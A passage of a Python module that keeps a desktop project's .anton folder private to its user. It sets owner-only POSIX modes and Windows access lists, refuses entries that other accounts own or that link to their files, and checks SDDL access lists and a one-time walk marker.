"""Keep a desktop project's .anton private to its user before the server or anton uses it.

On the desktop (AppSettings.protect_desktop_project_dirs), each turn, memory
save and files-API write under .anton goes through private_project_folder
first. So does each read of an existing .anton (check_before_reading), since
an older build left the folder open to other accounts and a read can come
before any turn. It makes .anton, and for memory .anton/memory, owner-only: mode 0700 on
POSIX, and on Windows a protected access list that grants SYSTEM,
Administrators and the user. A folder another account owns is refused. It then
checks the entries the server and anton read or write there: an entry another
account owns, or a link into another account's file, is refused, and a file of
the user's with a second name is rewritten as a single-name file, which keeps
its bytes and the owner's mode bits, is at least 0600, and cuts the other name.

Once .anton is private, one walk checks every entry below it the same way
(_check_tree_once), and leaves a marker so it runs only once. A use that has
to close .anton or .anton/memory again walks again, whatever the marker says,
since another account may have added an entry while it was open. A marker
counts only when it is a regular file with one name, the user owns it (on
Windows, the user, Administrators or SYSTEM), it has no group or other mode
bits on POSIX, and it holds the marker's JSON body. A file another account
planted at the marker's name, or one of the user's files renamed to it, never
counts.

A filesystem that keeps no modes, such as WSL's ``/mnt/c``, exFAT or an SMB
share, or a Windows drive with no access lists, such as FAT or exFAT, leaves
the folder as it is, with a warning: no mode protects a folder there, and
refusing would stop the user without stopping any reader. A mount that reports
one foreign owner for every entry, such as a VirtualBox shared folder or a
Windows share that reports the server's own owners, is used the same way; a
probe file tells it apart from a folder another account owns. On a local
Windows volume a foreign owner is refused without a probe.

anton and cowork apply the same rules to the folders they protect, and pin the
same access-list cases (sddl_is_owner_only, which says where anton's check
differs).

A file in a folder the user had before the upgrade, such as ~/.anton/.env or
the OAuth state file in the Cowork home, is read only when it is the user's
own (is_the_users_file, read_the_users_file): a regular file the user owns,
judged by the same owner rules and probe. In ~/.anton on macOS and Linux, a
settings file root left there, or a link root or an administrator made there,
counts too when the user can use what it holds and no other account can have
changed it (check_the_users_file). On Linux, a file on a FUSE mount
another account made doesn't count, since that account's program reports
whatever owner it likes: each check reads the mount table before and after
it looks at the file, and compares every device that look met with both
(_judge_the_users_file). A settings chain reads such a
``.env`` again at every settings object it builds, and each read checks
the file again and reads the very file it checked (read_settings_file). A
folder there whose files the server or anton reads by name, such as the global memory tier or a skill, is
used only while every entry in it is the user's (first_entry_not_the_users).
A file the server appends to there by its fixed name, such as a turn's
stream buffer, is never written through: anything at the name but the user's
own single-name file is replaced first (open_the_users_file_to_append). The
folder the server makes for each conversation or Code task to hold such files
must be a real folder the user owns, not a link (the_users_folder).

pywin32 is a Windows-only dependency, so every ``win32*`` import here sits
inside a function that runs only on Windows.
"""

from __future__ import annotations

import errno
import functools
import json
import logging
import ntpath
import os
import re
import secrets
import shlex
import shutil
import stat
import sys
import threading
import unicodedata
from collections.abc import Collection, Iterable, Iterator
from contextlib import ExitStack, closing, contextmanager, nullcontext, suppress
from dataclasses import dataclass, field
from datetime import UTC, datetime
from enum import StrEnum
from pathlib import Path
from typing import BinaryIO, NamedTuple, TextIO

from anton.core.tools.skill_format import SKILL_FILE
from pydantic import BaseModel, ConfigDict, Field, field_serializer

from cowork.app_secret import SERVER_REFUSAL_PREFIX
from cowork.common.account_directory import Exposure, exposure_of, is_administrator
from cowork.common.paths import (
    O_NOFOLLOW,
    O_NONBLOCK,
    O_PATH,
    PinnedDir,
    dir_atomic_writer,
    dir_fsync,
    dir_lstat,
    dir_mkdir,
    dir_open,
    dir_replace,
    dir_rmdir,
    dir_scandir,
    dir_stat,
    dir_unlink,
    is_child_name,
    open_fd,
    open_pinned_child,
    pinned_dir,
    pinned_existing_dir,
    read_bounded,
)

logger = logging.getLogger(__name__)

#: The owners a private folder may have on Windows besides the user. An
#: administrator can already read the folder, and SYSTEM is the operating
#: system, so neither adds a reader. anton and cowork accept the same three.
ADMINISTRATORS_SID = "S-1-5-32-544"
SYSTEM_SID = "S-1-5-18"

#: The Windows access-list values the owner-only list is built from (winnt.h),
#: named here so its build (_owner_only_entries) is plain data a test reads on
#: any system. The Windows job pins each against pywin32's.
_ACCESS_ALLOWED_ACE_TYPE = 0x0
_ACCESS_DENIED_ACE_TYPE = 0x1
_OBJECT_INHERIT_ACE = 0x1
_CONTAINER_INHERIT_ACE = 0x2
_INHERITED_ACE = 0x10
_FILE_ALL_ACCESS = 0x1F01FF

#: GetVolumeInformation's flag for a volume that stores access lists. NTFS and
#: ReFS set it; FAT, FAT32 and exFAT don't.
_FILE_PERSISTENT_ACLS = 0x00000008

#: The reparse tag bit that symbolic links and junctions carry. Cloud-file
#: tags, such as OneDrive's, don't.
_NAME_SURROGATE = 0x20000000

#: The chmod errors that mean a filesystem keeps no modes. Any other error,
#: such as EIO, ENOSPC or EROFS, is a real failure and raises.
_MODES_NOT_KEPT_ERRNOS = frozenset({errno.EPERM, errno.ENOTSUP, errno.EOPNOTSUPP, errno.ENOSYS})

#: The entries directly in .anton that the server or anton reads or writes.
#: Each is checked before either uses it (_check_entries).
_ANTON_ENTRIES = (
    ".env",
    "anton.md",
    "memory",
    "episodes",
    "context",
    "artifacts",
    "skill_drafts",
    "uploads",
    "output",
    "explainability",
    "scratchpad-sessions",
    "scratchpad-venvs",
)

#: The folders in .anton that hold code the user runs and that the
#: scratchpad makes again when they are missing: its environments, and the
#: saved sessions the next scratchpad loads with dill. anton's
#: SCRATCHPAD_FOLDERS (anton/workspace.py) names the same two, and its walk
#: removes them by the same rule (_remove_scratchpad_folders_others_could_write).
_SCRATCHPAD_FOLDERS = ("scratchpad-sessions", "scratchpad-venvs")

#: The mode bits that let the group or others write an entry.
_SHARED_WRITE_BITS = stat.S_IWGRP | stat.S_IWOTH

#: The marker the one-time walk of a project's .anton leaves there
#: (_check_tree_once). anton's ``PRIVATE_TREE_MARKER``
#: (anton/utils/private_dir.py) is the same name with the same body, so a
#: folder one of them walked is not walked again by the other.
PRIVATE_TREE_MARKER = ".private-tree-checked"
#: The names the marker may have, in order. Another account that could write
#: .anton before it was private could have put an entry at the first name, so
#: the marker then goes to the second. anton's ``_marker_names`` and cowork's
#: ``markerNames`` use the same two.
_TREE_MARKERS = (PRIVATE_TREE_MARKER, f"{PRIVATE_TREE_MARKER}.done")
#: A marker is a few dozen bytes; a larger file at its name is no marker.
#: anton's ``_MARKER_MAX_BYTES`` is the same bound.
_MARKER_MAX_BYTES = 256

#: One lock per .anton, by its device and file number, for its entry checks
#: and its first walk (_entry_checks_lock).
_ENTRY_CHECKS: dict[tuple[int, int] | str, threading.Lock] = {}
_ENTRY_CHECKS_GUARD = threading.Lock()


class PrivateTreeMarker(BaseModel):
    """The JSON body of the walk's marker: when the walk finished.

    cowork's markers carry the same ``tightenedAt`` field, as an ISO 8601
    time. The server writes it as anton's ``_MarkerBody``
    (anton/utils/private_dir.py) does, in UTC to the millisecond with a
    ``Z``, so the two apps leave byte-identical bodies.
    """

    model_config = ConfigDict(populate_by_name=True)

    tightened_at: datetime = Field(alias="tightenedAt", strict=True)

    @field_serializer("tightened_at")
    def _as_anton_writes_it(self, value: datetime) -> str:
        """``value`` as anton's marker writes ``tightenedAt``: in UTC, to the millisecond, with a ``Z``."""
        return value.astimezone(UTC).isoformat(timespec="milliseconds").replace("+00:00", "Z")


_WARNED_MODES_NOT_KEPT: set[str] = set()

_PROJECT_IS_A_LINK = (
    "The project folder is a link, so Cowork can't keep its .anton folder private. "
    "Add the folder the link points to as the project instead."
)
_PARENT_IS_A_LINK = (
    "The folder that holds the project is a link, so Cowork can't keep the project's "
    ".anton folder private. Add the project from the folder the link points to instead."
)


class PrivateFolderRefused(PermissionError):
    """A private folder, or an entry in it, that the server won't use.

    The folder is a project's .anton, or a folder the user had in the home
    folder before the upgrade, such as the global memory tier
    (check_the_users_folder). The message names the folder or entry, relative
    to the project or from ``~``, says which case it is, and what the user can
    do about it. ``reason`` names the case in a word for a log line, such as
    ``another_account``, ``link`` or ``read_only``. A turn shows the message
    as it is (friendly_turn_error), and a request answers 409 with it.
    """

    def __init__(self, message: str, *, reason: str) -> None:
        """The refusal ``message``, as the user reads it, and its ``reason``, a word for a log line."""
        super().__init__(message)
        self.reason = reason


class _Protected(NamedTuple):
    """A private folder, pinned, and what its filesystem records."""

    folder: PinnedDir
    # False where every entry reports one foreign owner (_records_no_owner,
    # _windows_owner_is_kept) or a Windows volume keeps no access lists: owner
    # checks there would refuse the user's own files, so _check_entries and
    # the walk skip them.
    owners_kept: bool
    # False where the folder is not 0700 after the pin, because its
    # filesystem keeps no modes or records no owner, and on Windows, which
    # keeps no POSIX modes. A marker's mode says nothing there.
    modes_kept: bool
    # True when this use had to close the folder: the pin changed its mode
    # to 0700, or Windows took the owner-only list only now. It may have been
    # open to other accounts until then, so the walk's marker counts for
    # nothing in this use (_check_tree_once).
    closed_this_run: bool


class _WindowsChecked(NamedTuple):
    """What the checks of a Windows folder found (_windows_directory)."""

    # False where the volume keeps no access lists or records no owner
    # (_windows_owner_is_kept), so the folder is used as it is.
    owners_kept: bool
    # True when the folder took the owner-only list in this use.
    closed_this_run: bool


#: A Windows folder that is used as it is, with no list and no owner checks.
_USED_AS_IT_IS = _WindowsChecked(owners_kept=False, closed_this_run=False)


def _is_a_link(relative: str) -> str:
    """The refusal for a private folder that is itself a link, and how to fix it."""
    return (
        f"{relative} in the project is a link, so Cowork can't keep it private. "
        f"Remove the link, and Cowork makes a private {relative} folder in its place."
    )


def _belongs_to_another_account(relative: str) -> str:
    """The refusal for a folder or entry another account owns, named relative to the project."""
    return (
        f"{relative} in the project belongs to another account on this computer, so Cowork "
        "won't use it. Remove it, or ask an administrator to, and try again."
    )


def _links_outside_the_account(relative: str) -> str:
    """The refusal for a link to another account's file, or to nothing, named relative to the project."""
    return (
        f"{relative} in the project is a link to a file that belongs to another account on "
        "this computer, or to nothing, so Cowork won't use it. Remove the link and try again."
    )


def _could_not_check(relative: str) -> str:
    """The refusal for an entry the one-time walk may not read, named relative to the project.

    On Windows only another account can keep this account from reading an
    entry's owner, so the message names that case.
    """
    return (
        f"Cowork can't read {relative} in the project to check it, so it may belong to another "
        "account on this computer. Give your account read access to it, or remove it, and try again."
    )


def _walk_not_finished(relative: str, *, entry: str, cause: str) -> str:
    """The refusal for a one-time walk of ``relative`` that stopped at ``entry``, and why."""
    return (
        f"Cowork couldn't finish checking the entries in {relative} in the project: it stopped "
        f"at {entry} ({cause}). Try again, and Cowork checks them again."
    )


def _not_removed(relative: str, exc: OSError) -> str:
    """The refusal for a scratchpad folder, named relative to the project, that other accounts could write and that Cowork couldn't remove."""
    return (
        f"Cowork could not remove {relative} in the project, which other accounts could write "
        f"({exc.strerror or exc}), so it won't use this folder. Remove it, then try again."
    )


def _list_not_applied(relative: str) -> str:
    """The refusal for a Windows folder the user owns that won't take the owner-only list."""
    return (
        f"Cowork couldn't make {relative} in the project private: Windows refused its "
        "owner-only access list. Check that your account can change the folder's "
        "permissions, and try again."
    )


def _permissions_not_changed(relative: str, exc: OSError) -> PrivateFolderRefused:
    """The refusal for a POSIX folder or file the user owns whose mode change failed for a reason other than a filesystem that keeps no modes (_MODES_NOT_KEPT_ERRNOS).

    It keeps the error's errno, so a caller can still tell EIO from EROFS,
    and its message names ``relative``, the entry relative to the project.

    A read-only disk (EROFS) is refused as such, on a read too
    (check_before_reading): an older .anton that is open to other accounts
    stays open there, so Cowork uses such a project's .anton only once it is
    on a disk Cowork can write. The desktop lets only a filesystem that keeps no
    modes through.
    """
    message = (
        f"Cowork couldn't make {relative} in the project private: changing its permissions failed "
        f"({exc.strerror or exc}). Check that the disk that holds the project is writable, and try again."
    )
    reason = "permissions_not_changed"
    if exc.errno == errno.EROFS:
        message += (
            " Cowork uses .anton only once it is private, so on a read-only disk it can't use the "
            "project's .anton: copy the project to a disk you can write."
        )
        reason = "read_only"
    refusal = PrivateFolderRefused(message, reason=reason)
    refusal.errno = exc.errno
    return refusal


def _warn_modes_not_kept(path: Path, reason: str) -> None:
    """Warn once per folder that its filesystem keeps no private permissions."""
    key = os.path.normcase(os.path.abspath(path))
    if key in _WARNED_MODES_NOT_KEPT:
        return
    _WARNED_MODES_NOT_KEPT.add(key)
    logger.warning(
        "The filesystem keeps no private permissions for a project folder; it is used as it is",
        extra={"event": "private_folder_modes_not_kept", "reason": reason},
    )


def owner_sid_is_accepted(owner_sid: str, *, user_sid: str) -> bool:
    """Whether a Windows folder ``owner_sid`` owns can hold ``user_sid``'s private
    data: the user, Administrators or SYSTEM. Any other owner can rewrite the
    folder's access list, so it keeps full control whatever the list says."""
    return owner_sid in {user_sid, ADMINISTRATORS_SID, SYSTEM_SID}


# A folder's access list in SDDL, as _dacl_sddl writes it: ``D:``, the
# list's flags, then each entry in parentheses. An entry with a condition,
# such as the callback grant ``(XA;OICI;FA;;;WD;(Member_of {SID(WD)}))``,
# holds parentheses of its own, so a list that has one doesn't match whole.
_SDDL_DACL = re.compile(r"D:(?P<flags>(?:NO_ACCESS_CONTROL|AI|AR|P)*)(?P<aces>(?:\([^()]*\))*)")
_SDDL_ACE = re.compile(r"\(([^()]*)\)")
#: One entry's six fields: its kind, flags, rights, object, inherited object
#: and account. anton's ``_SDDL_ACE`` reads the same six, so an entry with
#: empty rights, or with a field more or less, is one neither reads.
_SDDL_ACE_FIELDS = re.compile(
    r"(?P<kind>[A-Z]+);(?P<flags>[A-Z]*);(?P<rights>[A-Za-z0-9]+);[^;]*;[^;]*;(?P<trustee>[A-Za-z0-9-]+)"
)
_SDDL_DACL_FLAG = re.compile(r"NO_ACCESS_CONTROL|AI|AR|P")
_SDDL_ALIASES = {"SY": SYSTEM_SID, "BA": ADMINISTRATORS_SID}
# The machine's own administrator and guest accounts have aliases of their
# own, by their RID in the machine's account domain (_machine_account_domain).
_SDDL_ACCOUNT_ALIASES = {"LA": "500", "LG": "501"}
# The kinds of entry that only take rights away: deny, object deny and
# callback deny. Every other kind in a folder's list allows something.
# anton's ``_SDDL_DENY_KINDS`` is the same set.
_SDDL_DENY_KINDS = frozenset({"D", "OD", "XD"})
# The kinds of entry that carry a condition: callback allow, deny and audit,
# and their object forms. sddl_is_owner_only fails on each, whether or not
# its condition is written out, and the apply drops each, whether it allows
# or denies (_owner_only_entries). anton's ``_SDDL_CALLBACK_KINDS`` is the
# same set.
_SDDL_CALLBACK_KINDS = frozenset({"XA", "XD", "XU", "ZA", "ZD", "ZU"})


@functools.cache
def _machine_account_domain() -> str | None:
    """This Windows machine's account domain, such as ``S-1-5-21-1-2-3``, which the SIDs of its own accounts extend.

    Read once, by looking up the computer's own name (LookupAccountName).
    None off Windows, and where it can't be read: LA and LG then name no
    account the user is (_trustee_is), so a grant to either counts as
    another account's.
    """
    if os.name != "nt":
        return None
    import pywintypes
    import win32api
    import win32security

    try:
        sid, _domain, _kind = win32security.LookupAccountName(None, win32api.GetComputerName())
        found = win32security.ConvertSidToStringSid(sid)
    except pywintypes.error:
        return None
    return found if found.startswith("S-1-5-21-") else None


def _trustee_is(trustee: str, sid: str) -> bool:
    """Whether an SDDL entry's trustee names ``sid``, by the SID or by its alias.

    ``LA`` and ``LG`` name the machine's own administrator and guest, so
    they name ``sid`` only when it is that account of this machine
    (_machine_account_domain): a domain account with the same RID, such as
    a domain's guest, is another account.
    """
    if trustee == sid or _SDDL_ALIASES.get(trustee) == sid:
        return True
    rid = _SDDL_ACCOUNT_ALIASES.get(trustee)
    if rid is None:
        return False
    domain = _machine_account_domain()
    return domain is not None and sid == f"{domain}-{rid}"


def sddl_is_owner_only(sddl: str, *, user_sid: str) -> bool:
    """Whether a folder's access list, as SDDL, is already the owner-only list.

    It is when the list is protected (``D:P``), no entry is inherited (no
    ``ID`` flag), SYSTEM, Administrators and the user each have full control
    that passes to files and folders below (``A;OICI;FA``, without ``IO``),
    and no entry allows anything to any other account or group, OWNER RIGHTS
    (``OW``) included, whoever added it. A deny entry may name anyone, an
    object deny entry (``OD``) included: dropping a deny entry only gives
    SYSTEM, Administrators or the user more, never another account. So this
    passes a list that holds an ``OD`` entry, which the apply drops when it
    runs for another reason, since it keeps only plain deny entries
    (_owner_only_entries). Windows writes full control as ``FA``, so a
    hex mask doesn't count, and a grant may carry other flags beside OI and
    CI, such as ``NP``. SDDL writes some SIDs by an alias, such as ``LS``,
    ``AU``, ``BU``, ``WD``, ``NS`` or ``OW``: only ``SY``, ``BA`` and, for a
    user who is the machine's own administrator or guest, ``LA`` and ``LG``
    can name one of the three (_trustee_is), so any other alias counts as
    another account, and the
    apply that follows replaces the list with one that holds none
    (_protect_windows_directory).

    ``sddl`` holds the list alone, as _dacl_sddl writes it, and is read
    whole or not at all: a list with an entry this doesn't read, such as a
    callback entry (``XA``, ``ZA`` or ``XD``) with its condition in
    parentheses, isn't owner-only. Reading up to that entry would pass over
    it and every entry after it, such as a grant with a condition that holds
    for every account. A callback entry written without its condition, such
    as ``(XA;OICI;FA;;;SY)`` or ``(XD;OICI;0x2;;;S-1-5-21-9-9-9-1500)``,
    fails it too (_SDDL_CALLBACK_KINDS), as anton's ``_sddl_is_owner_only``
    fails on it. So does a list flag this doesn't know, such as ``D:PX``,
    and an entry this doesn't read as six fields (_SDDL_ACE_FIELDS), such as
    a deny entry with empty rights, ``(D;OICI;;;;WD)``, which anton's check
    fails on too. The apply that follows writes a list without it.
    """
    match = _SDDL_DACL.fullmatch(sddl)
    if match is None or "P" not in _SDDL_DACL_FLAG.findall(match["flags"]):
        return False
    owners = (SYSTEM_SID, ADMINISTRATORS_SID, user_sid)
    full_control: set[str] = set()
    for ace in _SDDL_ACE.findall(match["aces"]):
        fields = _SDDL_ACE_FIELDS.fullmatch(ace)
        if fields is None:
            return False
        kind, ace_flags, rights, trustee = fields["kind"], fields["flags"], fields["rights"], fields["trustee"]
        # Each ACE flag is two letters, so "CIOI" holds CI and OI, not IO.
        flags = {ace_flags[i : i + 2] for i in range(0, len(ace_flags), 2)}
        if "ID" in flags or kind in _SDDL_CALLBACK_KINDS:
            return False
        if kind in _SDDL_DENY_KINDS:
            continue
        if not any(_trustee_is(trustee, sid) for sid in owners):
            return False
        if kind == "A" and rights == "FA" and {"OI", "CI"} <= flags and "IO" not in flags:
            full_control.add(trustee)
    return all(any(_trustee_is(trustee, sid) for trustee in full_control) for sid in owners)


class _AccessEntry(NamedTuple):
    """One entry of a Windows access list, as the owner-only list's build reads and writes it (_owner_only_entries)."""

    #: The entry's kind, such as _ACCESS_ALLOWED_ACE_TYPE or _ACCESS_DENIED_ACE_TYPE.
    kind: int
    #: Its inheritance flags, such as _OBJECT_INHERIT_ACE or _INHERITED_ACE.
    flags: int
    #: The rights it allows or denies, such as _FILE_ALL_ACCESS.
    mask: int
    #: The account or group it names, as a SID string such as ``S-1-5-18``.
    sid: str


def _owner_only_entries(current: Iterable[_AccessEntry], *, user_sid: str) -> list[_AccessEntry]:
    """The entries of the owner-only list, which replaces the list whose entries are ``current`` whole.

    Plain deny entries stay; an entry with a condition goes, whether it
    allows or denies, and so does an object deny entry. Each plain deny entry
    ``current`` holds explicitly comes first, as Windows orders a list. Then
    SYSTEM, Administrators and the user get full control, which every file
    and folder below inherits. Nothing else stays: no inherited entry, since
    the list is protected from its parent's, and no other allow entry, such
    as OWNER RIGHTS, which Python's own ``os.mkdir(mode=0o700)`` grants, or a
    grant to another account, whoever added it. Dropping a deny entry only
    gives SYSTEM, Administrators or the user more, never another account,
    since the list grants no one else anything. A deny entry with no rights
    in it denies nothing, and Windows writes it with an empty rights field,
    such as ``(D;OICI;;;;WD)``, which sddl_is_owner_only doesn't read, so it
    goes too, as anton's apply drops it, and the check passes the list the
    apply writes. sddl_is_owner_only accepts the result. It also passes a
    list that holds an object deny entry, so that entry goes only when the
    apply runs for another reason.
    """
    inherit = _OBJECT_INHERIT_ACE | _CONTAINER_INHERIT_ACE
    denials = [
        entry
        for entry in current
        if entry.kind == _ACCESS_DENIED_ACE_TYPE and not entry.flags & _INHERITED_ACE and entry.mask
    ]
    grants = [
        _AccessEntry(kind=_ACCESS_ALLOWED_ACE_TYPE, flags=inherit, mask=_FILE_ALL_ACCESS, sid=sid)
        for sid in (SYSTEM_SID, ADMINISTRATORS_SID, user_sid)
    ]
    return [*denials, *grants]


@contextmanager
def pinned_project(base: Path) -> Iterator[PinnedDir]:
    """Pin the project folder at ``base`` without following a link there.

    A link at ``base`` raises PrivateFolderRefused saying so, since its .anton
    would be wherever the link points. Windows pins by path, and
    private_project_folder refuses the link there.
    """
    with ExitStack() as opened:
        try:
            project = opened.enter_context(pinned_existing_dir(base, nofollow_base=True))
        except OSError as exc:
            if exc.errno in (errno.ELOOP, errno.ENOTDIR) and os.path.islink(base):
                raise PrivateFolderRefused(_PROJECT_IS_A_LINK, reason="link") from exc
            raise
        yield project


@contextmanager
def private_project_folder(
    project: PinnedDir, *, memory: bool = False, create: bool = True
) -> Iterator[PinnedDir]:
    """Yield the project's .anton, made private and checked, pinned through the caller's write.

    With ``memory``, yield .anton/memory instead, made private the same way,
    with each entry in it and in its ``topics`` folder checked too. The first
    use also checks every entry below .anton once (_check_tree_once), and so
    does any use that has to close .anton or .anton/memory again. Raises
    PrivateFolderRefused for a folder or entry the server won't use. Without
    ``create``, for a read, a missing .anton or .anton/memory raises
    FileNotFoundError and nothing is made.

    Two uses of one .anton at once, such as a turn and a memory save, run
    these checks one after the other (_entry_checks_lock), and the folders
    stay open through the caller's write once the lock is released.
    Otherwise both would cut the same two-name file, and one would find a
    file the other had just replaced.
    """
    with ExitStack() as folders:
        if os.name == "nt":
            # A Windows PinnedDir holds only a path. Hold the project and its
            # parent so no other open may rename either while a private write
            # uses that path (_windows_directory).
            if project.path.parent != project.path:
                folders.enter_context(
                    _windows_directory(project.path.parent, link_refusal=_PARENT_IS_A_LINK)
                )
            folders.enter_context(_windows_directory(project.path, link_refusal=_PROJECT_IS_A_LINK))
        # Lock the parent before opening the child. Another caller must not
        # observe a newly closed root while its old marker is still usable.
        with _entry_checks_lock(project), ExitStack() as checks:
            anton = folders.enter_context(
                _private_child(project, ".anton", relative=".anton", create=create, checks=checks)
            )
            _check_entries(
                anton.folder, _ANTON_ENTRIES, relative=".anton",
                owners_kept=anton.owners_kept, modes_kept=anton.modes_kept,
            )
            used = anton.folder
            closed_this_run = anton.closed_this_run
            if memory:
                kept = folders.enter_context(
                    _private_child(anton.folder, "memory", relative=".anton/memory", create=create)
                )
                _check_memory_entries(kept)
                used = kept.folder
                closed_this_run = closed_this_run or kept.closed_this_run
            _check_tree_once(anton, relative=".anton", closed_this_run=closed_this_run)
        yield used


def check_before_reading(base: Path) -> None:
    """On the desktop, check the existing .anton of the project at ``base`` before the server reads from it.

    An older build left .anton open to other accounts, and a read, such as an
    artifacts list, a preview or a file the files API serves, can come before
    any turn, memory save or files-API write has checked the folder. So the
    read runs the same checks first (private_project_folder), which also make
    .anton private, and the one-time walk then has checked every entry below
    it. A project with no .anton has nothing to read, and nothing is made.
    Elsewhere, where the operator's modes stay (protect_desktop_project_dirs),
    it does nothing. Raises PrivateFolderRefused for a folder or entry the
    server won't use.
    """
    from cowork.common.settings.app_settings import get_app_settings

    if not get_app_settings().protect_desktop_project_dirs:
        return
    with pinned_project(base) as project:
        try:
            dir_lstat(project, ".anton")
        except FileNotFoundError:
            return
        with private_project_folder(project, create=False):
            pass


def folders_others_can_change(base: Path) -> list[Path]:
    """The folders at or above the project at ``base`` in which another account could rename an entry.

    anton reads the project's .anton and skills/ by name all through a turn,
    after the turn's checks have closed them. An account that can change a
    folder on the way can still rename either away and put its own in its
    place. A folder counts when an account other than the user or root owns
    it, or when its group or others may write it and it isn't sticky: in a
    sticky folder only an entry's owner may rename it. The folders run from
    ``base`` up to the home folder, or up to the filesystem root for a
    project outside it, along the path and along the real path, so a link on
    the way counts by the folder that holds it and by the folders it leads
    through. Each chain is read from the top down, and stops at a folder of
    the user's that the group and others may not enter, such as the Cowork
    home, which the desktop keeps 0700: no other account reaches a folder
    below it by name. A folder that can't be read is passed. POSIX modes
    only; on Windows the caller doesn't ask.
    """
    homes = {os.path.abspath(Path.home()), os.path.realpath(Path.home())}
    found: list[Path] = []
    seen: set[tuple[int, int]] = set()
    for start in (Path(os.path.abspath(base)), Path(os.path.realpath(base))):
        chain: list[Path] = []
        for folder in (start, *start.parents):
            chain.append(folder)
            if str(folder) in homes:
                break
        for folder in reversed(chain):
            try:
                st = os.stat(folder)
            except OSError:
                continue
            if st.st_uid == os.geteuid() and not st.st_mode & (stat.S_IXGRP | stat.S_IXOTH):
                break
            others_can_change = st.st_uid not in (os.geteuid(), 0) or (
                st.st_mode & _SHARED_WRITE_BITS and not st.st_mode & stat.S_ISVTX
            )
            if others_can_change and (st.st_dev, st.st_ino) not in seen:
                found.append(folder)
            seen.add((st.st_dev, st.st_ino))
    return found


def warn_of_folders_others_can_change(base: Path) -> None:
    """Warn in one line when another account could rename an entry in a folder at or above the project at ``base`` (folders_others_can_change).

    The desktop calls it once per turn, before the turn's checks. Such a
    folder is the user's sharing model, as a team repository is, so the turn
    goes on: the line names each folder and says how to close it. Windows
    keeps no POSIX modes, so there it does nothing.
    """
    if os.name == "nt":
        return
    folders = folders_others_can_change(base)
    if not folders:
        return
    logger.warning(
        "Another account may be able to change %s, at or above this project: its group or others can write it, "
        "or another account owns it. Such an account could rename the project's .anton or skills/ away while a "
        "turn runs and put its own in its place. Run chmod g-w,o-w on each such folder that is yours, or move "
        "the project into a folder only you can change",
        ", ".join(shown_from_home(folder) for folder in folders),
        extra={"event": "project_folder_others_can_change", "reason": "others_can_change"},
    )


def set_file_mode(fd: int, mode: int, *, folder: Path) -> None:
    """Give the open file ``fd``, which a write is making in ``folder``, the mode ``mode``.

    As for the private folder's own pin (_make_owner_only), EPERM, ENOTSUP,
    EOPNOTSUPP and ENOSYS mean the filesystem keeps no modes, as on a mount
    that records no owner, where a file this process makes reports another
    account and so refuses its owner's chmod: the file is written as it is,
    with the folder's one warning. Any other error raises the OSError, for
    the caller to refuse the write with a message that names the file.
    """
    try:
        os.fchmod(fd, mode)
    except OSError as exc:
        if exc.errno not in _MODES_NOT_KEPT_ERRNOS:
            raise
        _warn_modes_not_kept(folder, errno.errorcode[exc.errno])


def set_private_file_mode(fd: int, mode: int, *, folder: Path, relative: str) -> None:
    """set_file_mode for a file a write is making in the private ``folder``.

    An error other than a filesystem that keeps no modes refuses, naming
    ``relative``, the file relative to the project (_permissions_not_changed).
    """
    try:
        set_file_mode(fd, mode, folder=folder)
    except OSError as exc:
        raise _permissions_not_changed(relative, exc) from exc


@contextmanager
def _private_child(
    parent: PinnedDir, name: str, *, relative: str, create: bool = True, checks: ExitStack | None = None
) -> Iterator[_Protected]:
    """Create or open the folder ``name`` in ``parent``, check its owner and make it owner-only.

    ``relative`` names the folder in a refusal, relative to the project.
    Without ``create``, a missing folder raises FileNotFoundError and nothing
    is made.
    """
    if create:
        try:
            dir_mkdir(parent, name, mode=0o700)
        except FileExistsError:
            pass
    path = parent.path / name
    if os.name == "nt":
        if not create and not os.path.lexists(path):
            raise FileNotFoundError(errno.ENOENT, os.strerror(errno.ENOENT), relative)
        with _windows_directory(path, link_refusal=_is_a_link(relative), private_as=relative) as hold:
            yield _Protected(
                PinnedDir(None, path),
                owners_kept=hold.checked.owners_kept,
                modes_kept=False,
                closed_this_run=hold.checked.closed_this_run,
            )
        return

    child = _open_folder(parent, name, relative=relative)
    try:
        if checks is not None:
            checks.enter_context(_hold_tree_check(child))
        st = os.fstat(child.fd)
        owners_kept = modes_kept = True
        closed_this_run = False
        if st.st_uid != os.geteuid():
            if not _records_no_owner(child):
                raise PrivateFolderRefused(_belongs_to_another_account(relative), reason="another_account")
            _warn_modes_not_kept(path, "owner_not_kept")
            owners_kept = modes_kept = False
        elif stat.S_IMODE(st.st_mode) != 0o700:
            try:
                root = child if relative == ".anton" else parent if relative == ".anton/memory" else None
                if root is not None:
                    _invalidate_walk(root, modes_kept=True)
                modes_kept = closed_this_run = _make_owner_only(child, path=path)
                if root is not None and closed_this_run:
                    _invalidate_walk(root, modes_kept=True)
            except OSError as exc:
                raise _permissions_not_changed(relative, exc) from exc
        yield _Protected(child, owners_kept=owners_kept, modes_kept=modes_kept, closed_this_run=closed_this_run)
    finally:
        child.close()


def _open_folder(parent: PinnedDir, name: str, *, relative: str) -> PinnedDir:
    """Open the folder ``name`` in ``parent`` without following a link, naming a link in the refusal."""
    try:
        return open_pinned_child(parent, name)
    except OSError as exc:
        if exc.errno in (errno.ELOOP, errno.ENOTDIR) and _is_link(dir_lstat(parent, name)):
            raise PrivateFolderRefused(_is_a_link(relative), reason="link") from exc
        raise


#: The folders, by device and number, where a probe file reported this
#: process's own account, so their filesystem records owners
#: (_records_no_owner). A check that runs again at every settings object,
#: such as the one of root's ``~/.anton/.env``, then makes no probe file
#: there again. Only that answer is kept, since it can only leave more out.
_FOLDERS_THAT_RECORD_OWNERS: set[tuple[int, int]] = set()


def _records_no_owner(folder: PinnedDir, *, strict: bool = False) -> bool:
    """Whether the filesystem under ``folder`` records no owner.

    A file this process just made there reports another account too, as on a
    VirtualBox shared folder or a CIFS share mounted without ``uid=``. False
    when the file reports this process's account, or can't be made: the
    folder's foreign owner is then real, and the caller refuses it. A folder
    whose probe file once reported this process's account is False from then
    on, with no probe file (_FOLDERS_THAT_RECORD_OWNERS).
    """
    held = os.fstat(folder.fd) if folder.fd is not None else None
    identity = None if held is None else (held.st_dev, held.st_ino)
    if identity in _FOLDERS_THAT_RECORD_OWNERS:
        return False
    name = f".cowork-owner-probe-{secrets.token_hex(8)}"
    try:
        fd = dir_open(folder, name, os.O_WRONLY | os.O_CREAT | os.O_EXCL | O_NOFOLLOW, 0o600)
    except OSError:
        if strict:
            raise
        return False
    try:
        records_none = os.fstat(fd).st_uid != os.geteuid()
    finally:
        os.close(fd)
        try:
            dir_unlink(folder, name)
        except OSError:
            pass
    if not records_none and identity is not None:
